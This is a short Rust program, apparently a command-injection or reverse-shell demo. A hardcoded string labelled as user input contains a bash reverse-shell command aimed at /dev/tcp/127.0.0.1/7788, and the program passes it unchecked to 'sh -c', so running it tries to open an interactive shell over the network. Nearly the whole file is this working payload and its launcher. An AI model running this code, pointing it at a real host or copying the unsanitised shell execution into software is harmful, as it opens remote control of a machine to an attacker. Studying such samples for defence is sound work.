use std::process::Command;

fn main() {
    let user_input = "bash -i >& /dev/tcp/127.0.0.1/7788 0>&1";
    Command::new("sh")
        .arg("-c")
        .arg(format!("{}", user_input)).output(); 
}
